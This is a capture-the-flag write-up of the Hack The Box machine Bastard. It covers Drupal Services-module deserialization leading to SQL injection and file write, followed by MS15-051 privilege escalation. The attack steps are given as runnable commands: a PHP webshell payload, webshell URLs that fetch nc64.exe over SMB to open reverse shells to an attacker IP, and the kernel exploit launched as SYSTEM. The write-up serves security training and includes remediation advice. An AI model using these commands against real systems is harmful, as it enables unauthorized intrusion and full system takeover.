# Hack The Box — Bastard

**Platform:** Hack The Box
**Difficulty:** Medium
**OS:** Windows Server 2008 R2 Datacenter
**Target IP:** 10.10.10.9
**Skills:** Drupal 7 "Services" module PHP-deserialization chain (SQLi → cache manipulation → arbitrary file write), SMB-hosted payload delivery, MS15-051 (CVE-2015-1701) Win32k kernel privilege escalation
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Bastard runs a Drupal 7.54 site on IIS. The bundled **Services** module exposes a REST endpoint that deserializes attacker-controlled PHP objects, which chains into a SQL injection and, from there, into writing an arbitrary PHP file to disk — giving a web shell as `iusr` with no authentication required. Once a foothold is established, `systeminfo` shows a completely unpatched 2008 R2 host with no hotfixes applied, pointing straight at a known local kernel exploit (MS15-051) that escalates straight to `NT AUTHORITY\SYSTEM`.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 80 | Microsoft IIS httpd 7.5 |
| 135 | msrpc |
| 49154 | msrpc |

Port 80 is the entire attack surface here; the two RPC ports aren't used anywhere in this chain.

### Web enumeration
The site at port 80 is a Drupal installation showing only a login form and a welcome banner — nothing obviously exploitable at a glance. `robots.txt` lists dozens of disallowed paths (standard for Drupal, since it blocks crawlers from indexing internal/administrative routes), and one of the disallowed-but-still-fetchable paths is `/CHANGELOG.txt`, which Drupal ships by default and which discloses the exact core version: **7.54**.

`droopescan` confirms the Drupal install but doesn't surface anything beyond the version already known. A directory brute-force pass turns up a `rest` path and, among the results, a reference to `rest_endpoint` — the specific endpoint the Services module exposes once a REST server has been configured on a site. That endpoint name is the piece needed to target the module directly rather than guessing at Drupal core.

Cross-referencing "Drupal 7.54" + "Services module" against `searchsploit` returns a direct hit: **Drupal 7.x Module Services – Remote Code Execution** (EDB-ID 41564).

## Initial Access

**Technique: Drupal Services-module PHP object deserialization → SQL injection → cache poisoning → arbitrary file write**

The Services module accepts request bodies with `Content-Type: application/vnd.php.serialized`, meaning it will run PHP's `unserialize()` directly on attacker-supplied data sent to any REST endpoint the site has configured (here, `/rest/rest_endpoint`). This is the root vulnerability class: Drupal's query layer has classes (`SelectQueryExtender`, etc.) that implement `SelectQueryInterface`, and when one of these gets instantiated via deserialization with attacker-chosen internal properties, its string representation is used *directly* inside a SQL query the module builds for the `/user/login` resource — turning a type-confusion bug into a straightforward SQL injection with no authentication needed.

That injection is used to read the current endpoint's Drupal **cache** entry (the serialized definition of what the REST endpoint is allowed to do), which also leaks the site's admin credentials (username + password hash) along the way. The exploit then re-writes that same cache entry so the endpoint temporarily "believes" one of its resources is a file-upload handler, uses the modified endpoint to upload a file containing a PHP webshell, and finally restores the original cache so the tampering isn't left in place.

Downloading and configuring the public PoC:

```bash
searchsploit -m exploits/php/webapps/41564.php
```

```php
$url = 'http://10.10.10.9';
$endpoint_path = '/rest';
$endpoint = 'rest_endpoint';

$file = [
    'filename' => 'lord.php',
    'data'     => '<?php system($_REQUEST["cmd"]); ?>'
];
```

Running it (requires `php-curl`):

```bash
apt install php-curl
php exploit-41564.php
```

The script's three stages (SQLi → cache read → cache rewrite/upload/restore) write their intermediate state to `session.json` and `user.json`, and the admin password hash recovered along the way comes back as a `$S$...` Drupal 7 hash — a PHC-style salted SHA-512 construction that's deliberately slow (intentionally expensive to brute-force), which is why it isn't worth cracking here: the file-write primitive already gives code execution directly, so the hash is a side artifact rather than something that needs to be cracked to progress.

With `lord.php` written to the webroot, command execution is confirmed:

```bash
curl http://10.10.10.9/lord.php?cmd=whoami
# nt authority\iusr
```

`iusr` is IIS's built-in anonymous-execution account — the webshell is running with exactly the privilege level IIS grants anonymous requests, nothing more.

To get an interactive shell rather than one-shot command execution via `curl`, a Windows reverse-shell binary (`nc64.exe`) is hosted over SMB and pulled onto the target through the webshell itself — using a UNC path as the "command" is a common trick on Windows web shells since it lets the target fetch and execute a binary without needing an outbound HTTP client of its own:

```
http://10.10.10.9/lord.php?cmd=\\10.10.14.14\share\nc64.exe%20-e%20cmd.exe%2010.10.14.14%209001
```

```bash
nc -lnvp 9001
```

## Privilege Escalation

**Technique: MS15-051 — Win32k.sys ClientCopyImage kernel privilege escalation (CVE-2015-1701)**

`systeminfo` on the freshly-landed shell shows:

```
Host Name:    BASTARD
OS Name:      Microsoft Windows Server 2008 R2 Datacenter
OS Version:   6.1.7600 N/A Build 7600
Hotfix(s):    N/A
```

`Hotfix(s): N/A` is the critical signal — this build has received **no post-RTM patches at all**, so every kernel-mode vulnerability fixed in any later update is still present. That immediately points at local kernel exploits rather than anything web-facing, since the web-layer compromise is already complete. Cross-referencing the exact build against known unpatched vulnerabilities for 2008 R2 identifies **MS15-051** as applicable: a flaw in `win32k.sys`'s handling of `ClientCopyImage` that allows a low-privilege process to corrupt kernel memory and execute code with `SYSTEM` privileges. It's a logic/validation bug in how the kernel copies icon/cursor resource data on behalf of user-mode callers — the kernel ends up trusting attacker-controlled size/pointer values during that copy, giving reliable arbitrary write access from ring 3 into ring 0.

The prebuilt exploit binary is pulled down the same way the initial webshell payload was:

```
https://github.com/SecWiki/windows-kernel-exploits/blob/master/MS15-051/MS15-051-KB3045171.zip
```

```
\\10.10.14.14\share\ms15-051x64.exe "whoami"
```

Confirms SYSTEM-level command execution directly. To get an interactive shell out of it rather than one-shot output, the exploit is told to launch the same `nc64.exe` reverse shell as its payload command:

```bash
nc -nlvp 9002
```

```
\\10.10.14.14\share\ms15-051x64.exe "\\10.10.14.14\share\nc64.exe -e cmd.exe 10.10.14.14 9002"
```

This lands a shell running as `NT AUTHORITY\SYSTEM`.

Root flag: `C:\Users\Administrator\Desktop\root.txt` → `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Drupal Services module deserialization RCE | Module trusted `unserialize()` on user-supplied request bodies, letting attacker-chosen object types reach a SQL-query builder and ultimately a cache-based file-write primitive | Never enable `application/vnd.php.serialized` parsing unless strictly required; keep contributed modules patched and monitor Drupal Security Advisories for the specific modules in use |
| Information disclosure via `CHANGELOG.txt` | Default Drupal installation file discloses exact core version to any unauthenticated visitor | Remove or block access to `CHANGELOG.txt`/`README.txt` in production web server config |
| Fully unpatched OS (MS15-051) | Server had received zero post-RTM hotfixes, leaving a known, public kernel LPE exploit viable | Maintain a regular OS patching cadence; prioritize kernel-level (Win32k, etc.) advisories given their direct path to SYSTEM |

## Tools Used
- Nmap
- Gobuster/dirb (directory brute-forcing)
- droopescan
- Searchsploit / EDB-41564 (Drupal Services module RCE)
- Impacket `smbserver.py` (payload hosting)
- Netcat (`nc64.exe` for Windows reverse shells)
- MS15-051 (CVE-2015-1701) kernel exploit binary
